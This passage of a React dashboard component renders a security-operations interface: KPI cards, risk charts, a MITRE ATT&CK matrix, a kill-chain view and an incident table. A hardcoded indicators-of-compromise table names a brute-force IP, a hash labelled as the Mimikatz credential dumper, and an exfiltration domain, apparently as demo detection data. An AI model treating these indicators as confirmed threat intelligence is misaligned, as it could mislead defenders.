                    <p className="text-xs text-cyber-muted mt-1 font-sans">Autonomous ML-Driven Anomaly Isolation and Cognitive Threat Explanation Pipeline.</p>
                  </div>
                  <div className="flex items-center space-x-2 text-xxs font-mono bg-[#0b0f19]/70 border border-cyber-border px-3 py-2 rounded-lg">
                    <Radio className="h-3 w-3 text-cyber-primary animate-ping" />
                    <span className="text-cyber-text font-bold">MONITORING ENGINE ENGAGED</span>
                  </div>
                </div>
              </div>

              {/* Advanced Glassmorphism KPI Metrics Grid */}
              <div className="grid grid-cols-1 md:grid-cols-4 gap-4">
                <div className="bg-cyber-panel/40 backdrop-blur-md border border-white/5 hover:border-cyber-danger/30 rounded-xl p-5 shadow-lg transition-all duration-300 group">
                  <span className="text-xxs font-bold text-cyber-muted uppercase tracking-wider block">Active Incidents</span>
                  <div className="mt-2 flex items-baseline justify-between">
                    <span className="text-3xl font-extrabold text-cyber-danger font-mono group-hover:scale-105 transition-transform duration-300">
                      {openIncidents.length}
                    </span>
                    <div className="p-2.5 bg-cyber-danger/10 rounded-lg">
                      <Skull className="h-5 w-5 text-cyber-danger" />
                    </div>
                  </div>
                  <div className="mt-3 text-[10px] text-cyber-muted font-sans border-t border-cyber-border/40 pt-2 flex justify-between">
                    <span>CRITICAL SEVERITY:</span>
                    <span className="text-cyber-danger font-bold">{criticalThreats.length}</span>
                  </div>
                </div>

                <div className="bg-cyber-panel/40 backdrop-blur-md border border-white/5 hover:border-cyber-primary/30 rounded-xl p-5 shadow-lg transition-all duration-300 group">
                  <span className="text-xxs font-bold text-cyber-muted uppercase tracking-wider block">Tracked Assets</span>
                  <div className="mt-2 flex items-baseline justify-between">
                    <span className="text-3xl font-extrabold text-cyber-text font-mono group-hover:scale-105 transition-transform duration-300">{assets.length}</span>
                    <div className="p-2.5 bg-cyber-primary/10 rounded-lg">
                      <Server className="h-5 w-5 text-cyber-primary" />
                    </div>
                  </div>
                  <div className="mt-3 text-[10px] text-cyber-muted font-sans border-t border-cyber-border/40 pt-2 flex justify-between">
                    <span>CRITICAL SYSTEMS:</span>
                    <span className="text-cyber-primary font-bold">{assets.filter(a => a.criticality === 'critical').length}</span>
                  </div>
                </div>

                <div className="bg-cyber-panel/40 backdrop-blur-md border border-white/5 hover:border-cyber-success/30 rounded-xl p-5 shadow-lg transition-all duration-300 group">
                  <span className="text-xxs font-bold text-cyber-muted uppercase tracking-wider block">Security Telemetry Logs</span>
                  <div className="mt-2 flex items-baseline justify-between">
                    <span className="text-3xl font-extrabold text-cyber-success font-mono group-hover:scale-105 transition-transform duration-300">{logs.length}</span>
                    <div className="p-2.5 bg-cyber-success/10 rounded-lg">
                      <Terminal className="h-5 w-5 text-cyber-success" />
                    </div>
                  </div>
                  <div className="mt-3 text-[10px] text-cyber-muted font-sans border-t border-cyber-border/40 pt-2 flex justify-between">
                    <span>STREAMING EVENT RATE:</span>
                    <span className="text-cyber-success font-semibold">Active</span>
                  </div>
                </div>

                <div className="bg-cyber-panel/40 backdrop-blur-md border border-white/5 hover:border-cyber-warning/30 rounded-xl p-5 shadow-lg transition-all duration-300 group">
                  <span className="text-xxs font-bold text-cyber-muted uppercase tracking-wider block">System Threat Level</span>
                  <div className="mt-2 flex items-baseline justify-between">
                    <span className={`text-3xl font-extrabold font-mono group-hover:scale-105 transition-transform duration-300 ${
                      avgRisk >= 75 ? 'text-cyber-danger' : avgRisk >= 40 ? 'text-cyber-warning' : 'text-cyber-success'
                    }`}>
                      {avgRisk}%
                    </span>
                    <div className="p-2.5 bg-cyber-warning/10 rounded-lg">
                      <Activity className="h-5 w-5 text-cyber-warning animate-pulse" />
                    </div>
                  </div>
                  <div className="mt-3 text-[10px] text-cyber-muted font-sans border-t border-cyber-border/40 pt-2 flex justify-between">
                    <span>ALERT STATE:</span>
                    <span className={`font-bold ${avgRisk >= 75 ? 'text-cyber-danger' : 'text-cyber-success'}`}>
                      {avgRisk >= 75 ? 'BREACH WARNING' : 'NOMINAL SECURE'}
                    </span>
                  </div>
                </div>
              </div>

              {/* Dynamic SOC Analytics Charts */}
              <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
                
                {/* Incident Risk Curve */}
                <div className="lg:col-span-2 bg-cyber-panel/45 border border-cyber-border/70 rounded-xl p-5 shadow-2xl">
                  <div className="flex justify-between items-center mb-4 border-b border-cyber-border/40 pb-2">
                    <h3 className="text-xs font-bold text-cyber-text uppercase tracking-wider">Historical Incident Risk Assessment</h3>
                    <span className="text-xxs font-mono text-cyber-muted">UPDATES STREAMING</span>
                  </div>
                  <div className="h-64">
                    <ResponsiveContainer width="100%" height="100%">
                      <AreaChart data={riskData}>
                        <defs>
                          <linearGradient id="colorRiskGrad" x1="0" y1="0" x2="0" y2="1">
                            <stop offset="5%" stopColor="#ef4444" stopOpacity={0.3}/>
                            <stop offset="95%" stopColor="#ef4444" stopOpacity={0}/>
                          </linearGradient>
                        </defs>
                        <CartesianGrid strokeDasharray="2 2" stroke="#1e293b" />
                        <XAxis dataKey="name" stroke="#64748b" fontSize={9} />
                        <YAxis stroke="#64748b" fontSize={9} domain={[0, 100]} />
                        <Tooltip contentStyle={{ backgroundColor: '#131c2e', borderColor: '#1e293b', borderRadius: '8px' }} />
                        <Area type="monotone" dataKey="risk" stroke="#ef4444" fillOpacity={1} fill="url(#colorRiskGrad)" strokeWidth={2} />
                      </AreaChart>
                    </ResponsiveContainer>
                  </div>
                </div>

                {/* Threat Category Radar Graph */}
                <div className="bg-cyber-panel/45 border border-cyber-border/70 rounded-xl p-5 shadow-2xl flex flex-col justify-between">
                  <div className="flex justify-between items-center mb-4 border-b border-cyber-border/40 pb-2">
                    <h3 className="text-xs font-bold text-cyber-text uppercase tracking-wider">Telemetry Vectors</h3>
                    <span className="text-xxs font-mono text-cyber-muted">VECTOR DIST</span>
                  </div>
                  <div className="h-64 flex items-center justify-center">
                    <ResponsiveContainer width="100%" height="100%">
                      <RadarChart cx="50%" cy="50%" outerRadius="70%" data={[
                        { subject: 'Auth Failures', A: logs.filter(l => l.log_type === 'auth' && l.severity !== 'info').length, fullMark: 10 },
                        { subject: 'Process Anomalies', A: logs.filter(l => l.log_type === 'process').length, fullMark: 10 },
                        { subject: 'Risk Violations', A: incidents.length, fullMark: 10 },
                        { subject: 'Network Spike', A: logs.filter(l => l.log_type === 'network').length, fullMark: 10 },
                        { subject: 'Critical Alerts', A: criticalThreats.length, fullMark: 10 }
                      ]}>
                        <PolarGrid stroke="#1e293b" />
                        <PolarAngleAxis dataKey="subject" stroke="#64748b" fontSize={8} />
                        <PolarRadiusAxis stroke="#64748b" fontSize={8} />
                        <Radar name="Threat Load" dataKey="A" stroke="#06b6d4" fill="#06b6d4" fillOpacity={0.2} />
                      </RadarChart>
                    </ResponsiveContainer>
                  </div>
                </div>
              </div>

              {/* Lower Section: Attack timeline, Heatmap, and Top Target Assets */}
              <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
                
                {/* Asset Risk Heatmap Grid */}
                <div className="bg-cyber-panel/45 border border-cyber-border/70 rounded-xl p-5 shadow-2xl flex flex-col">
                  <div className="flex justify-between items-center mb-3 border-b border-cyber-border/40 pb-2">
                    <h3 className="text-xs font-bold text-cyber-text uppercase tracking-wider flex items-center">
                      <LayoutDashboard className="h-4.5 w-4.5 mr-2 text-cyber-primary" /> Asset Risk Heatmap
                    </h3>
                  </div>
                  <div className="grid grid-cols-2 gap-3 flex-1">
                    {assets.map(ast => (
                      <div 
                        key={ast.id} 
                        className={`p-3 rounded-lg border flex flex-col justify-between transition-all duration-300 hover:scale-[1.02] cursor-pointer ${getCriticalityColor(ast.criticality)}`}
                        onClick={() => setActiveTab('assets')}
                      >
                        <div>
                          <div className="text-xs font-extrabold truncate">{ast.name}</div>
                          <div className="text-[10px] font-mono mt-0.5">{ast.ip_address}</div>
                        </div>
                        <div className="text-[9px] font-mono uppercase tracking-wider font-semibold border-t border-white/5 pt-1.5 mt-2 flex justify-between">
                          <span>CRITICALITY:</span>
                          <span>{ast.criticality}</span>
                        </div>
                      </div>
                    ))}
                    {assets.length === 0 && (
                      <div className="col-span-2 text-center text-cyber-muted text-xxs py-12 font-mono">
                        NO ACTIVE ASSETS DETECTED. Run DEMO LAB Simulator.
                      </div>
                    )}
                  </div>
                </div>

                {/* Real-time Attack Timeline */}
                <div className="bg-cyber-panel/45 border border-cyber-border/70 rounded-xl p-5 shadow-2xl flex flex-col">
                  <div className="flex justify-between items-center mb-3 border-b border-cyber-border/40 pb-2">
                    <h3 className="text-xs font-bold text-cyber-text uppercase tracking-wider flex items-center">
                      <Activity className="h-4.5 w-4.5 mr-2 text-cyber-danger" /> Live Attack Timeline
                    </h3>
                  </div>
                  <div className="space-y-3 flex-1 overflow-y-auto scrollbar-thin max-h-[300px]">
                    {incidents.slice(0, 5).map((inc) => (
                      <div key={inc.id} className="relative pl-6 pb-2 border-l border-cyber-border/60 last:border-0 last:pb-0">
                        {/* Dot indicator */}
                        <span className={`absolute left-[-4.5px] top-1.5 h-2 w-2 rounded-full ring-4 ${
                          inc.severity === 'critical' ? 'bg-cyber-danger ring-cyber-danger/20' : 'bg-cyber-warning ring-cyber-warning/20'
                        }`} />
                        <div className="text-xs font-extrabold text-cyber-text leading-tight">{inc.title}</div>
                        <div className="text-[9px] font-mono text-cyber-muted mt-0.5 flex justify-between">
                          <span>PLAYBOOK: {inc.automated_action_taken.replace('_', ' ').toUpperCase()}</span>
                          <span>{new Date(inc.created_at).toLocaleTimeString()}</span>
                        </div>
                      </div>
                    ))}
                    {incidents.length === 0 && (
                      <div className="text-center text-cyber-muted py-12 font-mono text-xxs">No active intrusions flagged.</div>
                    )}
                  </div>
                </div>

                {/* AI SOC Analyst Advisory Panel */}
                <div className="bg-cyber-panel/45 border border-cyber-border/70 rounded-xl p-5 shadow-2xl flex flex-col justify-between">
                  <div className="flex justify-between items-center mb-3 border-b border-cyber-border/40 pb-2">
                    <h3 className="text-xs font-bold text-cyber-text uppercase tracking-wider flex items-center">
                      <CpuIcon className="h-4.5 w-4.5 mr-2 text-cyber-primary" /> Autonomous AI Insights
                    </h3>
                  </div>
                  <div className="space-y-3 flex-1 overflow-y-auto text-xxs leading-relaxed font-sans bg-black/30 border border-cyber-border/60 p-3 rounded-lg mb-2 scrollbar-thin">
                    {incidents.length > 0 ? (
                      <>
                        <p className="text-cyber-text font-bold uppercase tracking-wider text-[9px] border-b border-white/5 pb-1 flex items-center">
                          <Zap className="h-3 w-3 mr-1 text-cyber-warning animate-pulse" /> Threat Analysis Summary:
                        </p>
                        <p className="text-cyber-muted">
                          System scanned {incidents.length} anomalies. Anomaly correlation engine identified {criticalThreats.length} critical attack pattern signatures mapping directly to active intrusion states.
                        </p>
                        <p className="text-cyber-text font-semibold mt-2">Active Recommendations:</p>
                        <ul className="list-disc pl-3 text-cyber-muted space-y-1">
                          <li>Isolate network boundaries of top attacked assets.</li>
                          <li>Trigger automatic Playbook remediation controls.</li>
                          <li>Review suspicious commands in system log console.</li>
                        </ul>
                      </>
                    ) : (
                      <p className="text-center text-cyber-muted py-10 font-mono">No security incident data analyzed yet.</p>
                    )}
                  </div>
                  <button 
                    onClick={() => setActiveTab('copilot')} 
                    className="w-full bg-cyber-primary/10 hover:bg-cyber-primary/20 border border-cyber-primary/30 text-cyber-primary text-xs font-bold py-2 rounded-lg transition"
                  >
                    Open AI Security Assistant
                  </button>
                </div>

              </div>
            </div>
          )}

          {activeTab === 'mitre' && (
            <div className="space-y-6 animate-fade-in">
              <div className="bg-cyber-panel/40 backdrop-blur border border-cyber-border rounded-xl p-6">
                <h2 className="text-xl font-extrabold text-white tracking-wide uppercase">MITRE ATT&CK Matrix Mapping</h2>
                <p className="text-xs text-cyber-muted mt-1 font-sans">Tactics and techniques observed across historical security incidents. Red highlighted cells represent active mapping.</p>
              </div>

              {/* MITRE Grid Matrix layout */}
              <div className="grid grid-cols-1 md:grid-cols-6 gap-3">
                {/* 1. Initial Access */}
                <div className="border border-cyber-border bg-[#131c2e]/20 rounded-lg p-3 space-y-2">
                  <div className="text-[10px] font-bold text-cyber-primary uppercase tracking-wider border-b border-cyber-border pb-1">Initial Access</div>
                  <div className={`p-2 rounded border text-xxs font-mono ${hasMitreTechnique('T1190') ? 'bg-cyber-danger/20 border-cyber-danger text-white' : 'bg-black/20 border-cyber-border/40 text-cyber-muted'}`}>
                    <strong>T1190</strong> Exploit Public App
                  </div>
                  <div className={`p-2 rounded border text-xxs font-mono ${hasMitreTechnique('T1133') ? 'bg-cyber-danger/20 border-cyber-danger text-white' : 'bg-black/20 border-cyber-border/40 text-cyber-muted'}`}>
                    <strong>T1133</strong> External Services
                  </div>
                </div>

                {/* 2. Execution */}
                <div className="border border-cyber-border bg-[#131c2e]/20 rounded-lg p-3 space-y-2">
                  <div className="text-[10px] font-bold text-cyber-primary uppercase tracking-wider border-b border-cyber-border pb-1">Execution</div>
                  <div className={`p-2 rounded border text-xxs font-mono ${hasMitreTechnique('T1059') ? 'bg-cyber-danger/20 border-cyber-danger text-white' : 'bg-black/20 border-cyber-border/40 text-cyber-muted'}`}>
                    <strong>T1059</strong> Command/Script Interpreter
                  </div>
                  <div className={`p-2 rounded border text-xxs font-mono ${hasMitreTechnique('T1204') ? 'bg-cyber-danger/20 border-cyber-danger text-white' : 'bg-black/20 border-cyber-border/40 text-cyber-muted'}`}>
                    <strong>T1204</strong> User Execution
                  </div>
                </div>

                {/* 3. Credential Access */}
                <div className="border border-cyber-border bg-[#131c2e]/20 rounded-lg p-3 space-y-2">
                  <div className="text-[10px] font-bold text-cyber-primary uppercase tracking-wider border-b border-cyber-border pb-1">Credential Access</div>
                  <div className={`p-2 rounded border text-xxs font-mono ${hasMitreTechnique('T1110') ? 'bg-cyber-danger/20 border-cyber-danger text-white shadow-[0_0_8px_rgba(239,68,68,0.2)]' : 'bg-black/20 border-cyber-border/40 text-cyber-muted'}`}>
                    <strong>T1110</strong> Brute Force SSH/RDP
                  </div>
                  <div className={`p-2 rounded border text-xxs font-mono ${hasMitreTechnique('T1003') ? 'bg-cyber-danger/20 border-cyber-danger text-white shadow-[0_0_8px_rgba(239,68,68,0.2)]' : 'bg-black/20 border-cyber-border/40 text-cyber-muted'}`}>
                    <strong>T1003</strong> OS Credential Dumping
                  </div>
                </div>

                {/* 4. Discovery */}
                <div className="border border-cyber-border bg-[#131c2e]/20 rounded-lg p-3 space-y-2">
                  <div className="text-[10px] font-bold text-cyber-primary uppercase tracking-wider border-b border-cyber-border pb-1">Discovery</div>
                  <div className={`p-2 rounded border text-xxs font-mono ${hasMitreTechnique('T1046') ? 'bg-cyber-danger/20 border-cyber-danger text-white shadow-[0_0_8px_rgba(239,68,68,0.2)]' : 'bg-black/20 border-cyber-border/40 text-cyber-muted'}`}>
                    <strong>T1046</strong> Network Service Scan
                  </div>
                  <div className={`p-2 rounded border text-xxs font-mono ${hasMitreTechnique('T1082') ? 'bg-cyber-danger/20 border-cyber-danger text-white' : 'bg-black/20 border-cyber-border/40 text-cyber-muted'}`}>
                    <strong>T1082</strong> System Info Discovery
                  </div>
                </div>

                {/* 5. Exfiltration */}
                <div className="border border-cyber-border bg-[#131c2e]/20 rounded-lg p-3 space-y-2">
                  <div className="text-[10px] font-bold text-cyber-primary uppercase tracking-wider border-b border-cyber-border pb-1">Exfiltration</div>
                  <div className={`p-2 rounded border text-xxs font-mono ${hasMitreTechnique('T1048') ? 'bg-cyber-danger/20 border-cyber-danger text-white shadow-[0_0_8px_rgba(239,68,68,0.2)]' : 'bg-black/20 border-cyber-border/40 text-cyber-muted'}`}>
                    <strong>T1048</strong> Exfiltration Over Port
                  </div>
                </div>

                {/* 6. Impact */}
                <div className="border border-cyber-border bg-[#131c2e]/20 rounded-lg p-3 space-y-2">
                  <div className="text-[10px] font-bold text-cyber-primary uppercase tracking-wider border-b border-cyber-border pb-1">Impact</div>
                  <div className={`p-2 rounded border text-xxs font-mono ${hasMitreTechnique('T1485') ? 'bg-cyber-danger/20 border-cyber-danger text-white' : 'bg-black/20 border-cyber-border/40 text-cyber-muted'}`}>
                    <strong>T1485</strong> Data Destruction
                  </div>
                  <div className={`p-2 rounded border text-xxs font-mono ${hasMitreTechnique('T1489') ? 'bg-cyber-danger/20 border-cyber-danger text-white' : 'bg-black/20 border-cyber-border/40 text-cyber-muted'}`}>
                    <strong>T1489</strong> Service Stop
                  </div>
                </div>
              </div>

              {/* Threat Intel panel & Kill Chain Map */}
              <div className="grid grid-cols-1 lg:grid-cols-2 gap-6">
                
                {/* Cyber Kill Chain Visual Map */}
                <div className="bg-cyber-panel border border-cyber-border rounded-xl p-5 shadow-2xl">
                  <h3 className="text-xs font-bold text-cyber-text uppercase tracking-wider mb-4 border-b border-cyber-border pb-2">Unified Threat Kill Chain Stages</h3>
                  <div className="flex flex-col space-y-3 font-mono text-[10px]">
                    <div className="flex justify-between items-center bg-[#0b0f19]/40 border border-cyber-border p-2 rounded-lg">
                      <span className="text-cyber-muted">Stage 1: RECONNAISSANCE</span>
                      <span className={`px-2 py-0.5 rounded font-bold ${hasMitreTechnique('T1046') ? 'bg-cyber-danger/20 text-cyber-danger border-cyber-danger/30 animate-pulse' : 'bg-cyber-success/10 text-cyber-success'}`}>
                        {hasMitreTechnique('T1046') ? 'OBSERVED' : 'NOMINAL'}
                      </span>
                    </div>
                    <div className="flex justify-between items-center bg-[#0b0f19]/40 border border-cyber-border p-2 rounded-lg">
                      <span className="text-cyber-muted">Stage 2: INTIAL ACCESS</span>
                      <span className={`px-2 py-0.5 rounded font-bold ${hasMitreTechnique('T1110') ? 'bg-cyber-danger/20 text-cyber-danger border-cyber-danger/30' : 'bg-cyber-success/10 text-cyber-success'}`}>
                        {hasMitreTechnique('T1110') ? 'EXPLOITED' : 'NOMINAL'}
                      </span>
                    </div>
                    <div className="flex justify-between items-center bg-[#0b0f19]/40 border border-cyber-border p-2 rounded-lg">
                      <span className="text-cyber-muted">Stage 3: CREDENTIAL EXPLOITATION</span>
                      <span className={`px-2 py-0.5 rounded font-bold ${hasMitreTechnique('T1003') ? 'bg-cyber-danger/20 text-cyber-danger border-cyber-danger/30' : 'bg-cyber-success/10 text-cyber-success'}`}>
                        {hasMitreTechnique('T1003') ? 'ACTIVE' : 'NOMINAL'}
                      </span>
                    </div>
                    <div className="flex justify-between items-center bg-[#0b0f19]/40 border border-cyber-border p-2 rounded-lg">
                      <span className="text-cyber-muted">Stage 4: ACTIONS ON OBJECTIVES (LEAK)</span>
                      <span className={`px-2 py-0.5 rounded font-bold ${hasMitreTechnique('T1048') ? 'bg-cyber-danger/20 text-cyber-danger border-cyber-danger/30' : 'bg-cyber-success/10 text-cyber-success'}`}>
                        {hasMitreTechnique('T1048') ? 'EXFILTRATION DETECTED' : 'NOMINAL'}
                      </span>
                    </div>
                  </div>
                </div>

                {/* Threat IOC Repository Viewer */}
                <div className="bg-cyber-panel border border-cyber-border rounded-xl p-5 shadow-2xl">
                  <h3 className="text-xs font-bold text-cyber-text uppercase tracking-wider mb-4 border-b border-cyber-border pb-2">Active IOC (Indicators of Compromise) Repository</h3>
                  <div className="overflow-x-auto">
                    <table className="w-full text-left text-xxs font-mono">
                      <thead>
                        <tr className="border-b border-cyber-border text-cyber-muted">
                          <th className="py-2">Indicator Type</th>
                          <th className="py-2">Value</th>
                          <th className="py-2">Mapped Threat Category</th>
                        </tr>
                      </thead>
                      <tbody className="divide-y divide-cyber-border/40 text-cyber-text">
                        <tr>
                          <td className="py-2.5 font-bold text-cyber-danger">IP ADDR</td>
                          <td>185.220.101.42 (Tor exit)</td>
                          <td>Brute Force / SSH attack attempts</td>
                        </tr>
                        <tr>
                          <td className="py-2.5 font-bold text-cyber-danger">MD5 HASH</td>
                          <td>b38f8cf62261a8ef1a7a1b94d754ff12</td>
                          <td>Mimikatz LSA Credential Dumper tool</td>
                        </tr>
                        <tr>
                          <td className="py-2.5 font-bold text-cyber-warning">DOMAIN</td>
                          <td>exfil-gateway-dns.cc</td>
                          <td>Tunneling and exfiltration target host</td>
                        </tr>
                      </tbody>
                    </table>
                  </div>
                </div>

              </div>
            </div>
          )}

          {activeTab === 'incidents' && (
            <div className="space-y-6 animate-fade-in">
              <div className="grid grid-cols-1 lg:grid-cols-3 gap-6">
                
                {/* Advanced Incidents Database */}
                <div className="lg:col-span-2 bg-cyber-panel border border-cyber-border rounded-xl p-5 shadow-2xl flex flex-col h-[650px]">
                  <div className="flex justify-between items-center mb-4 border-b border-cyber-border pb-2">
                    <div className="flex items-center space-x-2">
                      <h3 className="text-xs font-bold text-cyber-text uppercase tracking-wider">SOC Attack Incident Database</h3>
                      <span className="bg-cyber-danger/10 border border-cyber-danger/30 text-cyber-danger text-[10px] px-2 py-0.5 rounded-full font-bold">
                        {openIncidents.length} OPEN
                      </span>
                    </div>
                    {/* Filters */}
                    <div className="flex items-center space-x-2 text-xxs">
                      <Filter className="h-3 w-3 text-cyber-muted" />
                      <select 
                        value={incidentFilter}
                        onChange={(e) => setIncidentFilter(e.target.value as any)}
                        className="bg-[#0b0f19] border border-cyber-border rounded px-2.5 py-1 text-cyber-text"
                      >
                        <option value="all">ALL STATES</option>
                        <option value="open">OPEN</option>
                        <option value="investigating">INVESTIGATING</option>
                        <option value="resolved">RESOLVED</option>
                      </select>
                    </div>
                  </div>

                  <div className="flex-1 overflow-y-auto scrollbar-thin">
                    <table className="w-full text-left text-xs border-collapse">
                      <thead>
                        <tr className="border-b border-cyber-border text-cyber-muted text-xxs font-mono">
                          <th className="py-2">Intrusion Details</th>
                          <th className="py-2">Risk index</th>
                          <th className="py-2">Severity</th>
                          <th className="py-2">Remediation Action</th>
                          <th className="py-2">Workflow State</th>
                        </tr>
                      </thead>
                      <tbody className="divide-y divide-cyber-border/40">
                        {incidents
                          .filter(inc => incidentFilter === 'all' ? true : inc.status === incidentFilter)
                          .map((inc) => (
                            <tr 
                              key={inc.id} 
                              onClick={() => setSelectedIncident(inc)}
                              className={`cursor-pointer transition-all duration-200 border-l-2 ${
                                selectedIncident?.id === inc.id 
                                  ? 'bg-cyber-primary/5 border-cyber-primary' 
                                  : 'border-transparent hover:bg-cyber-panel/40'
                              }`}
                            >
                              <td className="py-3 px-2">
                                <div className="font-extrabold text-cyber-text leading-tight">{inc.title}</div>
                                <div className="text-[10px] font-mono text-cyber-muted mt-0.5 truncate max-w-sm">{inc.id}</div>
                              </td>
                              <td className="py-3 font-mono font-bold text-cyber-danger">{inc.risk_score}/100</td>
                              <td className="py-3">
                                <span className={`px-2 py-0.5 rounded-full text-[10px] font-semibold ${getSeverityBadge(inc.severity)}`}>
                                  {inc.severity.toUpperCase()}
                                </span>
                              </td>
                              <td className="py-3 font-mono text-[10px] text-cyber-primary">{inc.automated_action_taken.replace('_', ' ').toUpperCase()}</td>
                              <td className="py-3">
                                <span className={`px-2 py-0.5 rounded text-[10px] uppercase font-mono tracking-wider ${
                                  inc.status === 'open' ? 'bg-cyber-danger/10 text-cyber-danger border border-cyber-danger/30' :
                                  inc.status === 'investigating' ? 'bg-cyber-warning/10 text-cyber-warning border border-cyber-warning/30' :
                                  'bg-cyber-success/10 text-cyber-success border border-cyber-success/30'
                                }`}>{inc.status}</span>
                              </td>
                            </tr>
                          ))}
                        {incidents.length === 0 && (
                          <tr>
                            <td colSpan={5} className="py-20 text-center text-cyber-muted font-sans text-xs">NO SECURITY INCIDENTS DETECTED</td>
                          </tr>
                        )}
                      </tbody>
                    </table>
                  </div>
                </div>

                {/* Incident Detail / Explainer Panel */}
                <div className="bg-cyber-panel border border-cyber-border rounded-xl p-5 flex flex-col h-[650px] shadow-2xl justify-between">
                  {selectedIncident ? (
                    <div className="space-y-4 flex flex-col h-full justify-between">
                      {/* Top Header */}
                      <div className="border-b border-cyber-border/60 pb-3 flex justify-between items-start">
                        <div>
                          <span className="text-xxs font-mono text-cyber-primary tracking-widest font-bold">SECURITY INVESTIGATOR</span>
                          <h3 className="text-base font-extrabold text-white leading-tight mt-1">{selectedIncident.title}</h3>
                        </div>
                        <div className="flex space-x-1.5">
                          <button 
                            onClick={() => exportIncidentReport('pdf')} 
                            className="flex items-center space-x-1 px-2.5 py-1 text-xxs bg-red-950/40 border border-red-800/40 hover:bg-red-950/60 hover:border-red-600/60 rounded text-red-400 font-mono transition"
                            title="Export PDF Report"
                          >
                            <Download className="h-3 w-3" />
                            <span>PDF</span>
                          </button>
                          <button 
                            onClick={() => exportIncidentReport('csv')} 
                            className="flex items-center space-x-1 px-2.5 py-1 text-xxs bg-emerald-950/40 border border-emerald-800/40 hover:bg-emerald-950/60 hover:border-emerald-600/60 rounded text-emerald-400 font-mono transition"
                            title="Export CSV Payload"
                          >
                            <FileSpreadsheet className="h-3 w-3" />
                            <span>CSV</span>
                          </button>
                          <button 
                            onClick={() => exportIncidentReport('json')} 
                            className="flex items-center space-x-1 px-2.5 py-1 text-xxs bg-cyan-950/40 border border-cyan-800/40 hover:bg-cyan-950/60 hover:border-cyan-600/60 rounded text-cyan-400 font-mono transition"
                            title="Export JSON Payload"
                          >
                            <FileText className="h-3 w-3" />
                            <span>JSON</span>
                          </button>
                        </div>
                      </div>

                      {/* Summary Tabs */}
                      <div className="flex border-b border-cyber-border/40 text-xxs font-mono">
                        <button 
                          onClick={() => setIncidentTab('executive')}
                          className={`pb-2 px-3 border-b-2 font-bold ${incidentTab === 'executive' ? 'border-cyber-primary text-cyber-primary' : 'border-transparent text-cyber-muted'}`}
                        >
                          EXECUTIVE
                        </button>
                        <button 
                          onClick={() => setIncidentTab('technical')}
                          className={`pb-2 px-3 border-b-2 font-bold ${incidentTab === 'technical' ? 'border-cyber-primary text-cyber-primary' : 'border-transparent text-cyber-muted'}`}
                        >
                          TECHNICAL
                        </button>
                        <button 
                          onClick={() => setIncidentTab('checklist')}
                          className={`pb-2 px-3 border-b-2 font-bold ${incidentTab === 'checklist' ? 'border-cyber-primary text-cyber-primary' : 'border-transparent text-cyber-muted'}`}
                        >
                          PLAYBOOK CHECKLIST
                        </button>
                        <button 
                          onClick={() => setIncidentTab('raw')}
                          className={`pb-2 px-3 border-b-2 font-bold ${incidentTab === 'raw' ? 'border-cyber-primary text-cyber-primary' : 'border-transparent text-cyber-muted'}`}
                        >
                          RAW PAYLOAD
                        </button>
                      </div>

                      {/* Tab Contents */}
                      <div className="flex-1 overflow-y-auto text-xs py-2 scrollbar-thin">
                        {incidentTab === 'executive' && (
                          <div className="space-y-3 font-sans text-cyber-text leading-relaxed">
                            <div>
                              <span className="text-cyber-muted uppercase tracking-wider font-extrabold text-[9px] block">Threat Scenario</span>
                              <p className="bg-[#0b0f19]/40 border border-cyber-border/60 p-3 rounded-lg mt-1">{selectedIncident.description}</p>
                            </div>
                            
                            <div className="grid grid-cols-2 gap-2 mt-2">
                              <div className="bg-[#0b0f19]/40 p-2.5 rounded-lg border border-cyber-border/50 text-center">
                                <span className="text-cyber-muted text-xxs block font-mono">MITRE Risk Metric</span>
                                <span className="text-xl font-extrabold text-cyber-danger font-mono mt-1 block">{selectedIncident.risk_score}%</span>
                              </div>
                              <div className="bg-[#0b0f19]/40 p-2.5 rounded-lg border border-cyber-border/50 text-center">
                                <span className="text-cyber-muted text-xxs block font-mono">Detection Confidence</span>
                                <span className="text-xl font-extrabold text-cyber-primary font-mono mt-1 block">{Math.round(selectedIncident.confidence * 100)}%</span>
                              </div>
                            </div>

                            <div>
                              <div className="flex justify-between items-center mb-1">
                                <span className="text-cyber-muted uppercase tracking-wider font-extrabold text-[9px]">AI Explainers Advisory</span>
                                <button 
                                  onClick={() => handleExplain(selectedIncident.id)}
                                  disabled={explaining}
                                  className="text-xxs bg-cyber-primary hover:bg-cyan-500 text-black px-2.5 py-1 rounded font-extrabold transition flex items-center space-x-1"
                                >
                                  <RefreshCw className={`h-2.5 w-2.5 ${explaining ? 'animate-spin' : ''}`} />
                                  <span>{selectedIncident.suggested_mitigation ? 'REGENERATE' : 'ADVISE ME'}</span>
                                </button>
                              </div>
                              
                              {explaining ? (
                                <div className="p-4 bg-black/40 border border-cyber-border rounded text-center text-cyber-muted font-mono animate-pulse text-xxs">
                                  Cognitive cluster compiling remediation checklist from neural weights...
                                </div>
                              ) : selectedIncident.suggested_mitigation ? (
                                <div className="p-3 bg-cyber-primary/5 border border-cyber-primary/20 rounded font-sans text-cyber-text leading-relaxed text-xs max-h-56 overflow-y-auto whitespace-pre-line scrollbar-thin">
                                  {selectedIncident.suggested_mitigation}
                                </div>
                              ) : (
                                <div className="p-3 bg-black/20 border border-cyber-border rounded text-center text-cyber-muted font-mono text-xxs">
                                  Click "ADVISE ME" above to generate a local Qwen explanation.
                                </div>
                              )}
                            </div>
                          </div>
                        )}

                        {incidentTab === 'technical' && (
                          <div className="space-y-4 font-mono text-xxs">
                            <div>
                              <span className="text-cyber-muted uppercase tracking-wider font-extrabold text-[9px] block mb-1">Observed Threat Markers</span>
                              <div className="bg-black/40 border border-cyber-border p-2.5 rounded-lg space-y-1 text-cyber-text">
                                <div><span className="text-cyber-muted">THREAT CATEGORY:</span> {selectedIncident.threat_category.toUpperCase()}</div>
                                <div><span className="text-cyber-muted">SEVERITY LEVEL:</span> {selectedIncident.severity.toUpperCase()}</div>
                                <div><span className="text-cyber-muted">PLAYBOOK REMEDIAL ACTION:</span> {selectedIncident.automated_action_taken.toUpperCase()}</div>
                                <div><span className="text-cyber-muted">DETECTION ENGINE:</span> scikit-learn RFC Ensemble</div>
                              </div>
                            </div>

                            <div>
                              <span className="text-cyber-muted uppercase tracking-wider font-extrabold text-[9px] block mb-1">Security Recommendations</span>
                              <div className="bg-black/20 border border-cyber-border p-2.5 rounded-lg text-cyber-muted leading-relaxed">
                                Review host audit trails for matching file processes. Verify ingress ports in firewall logs. Add target source IP block policy rules to core routes.
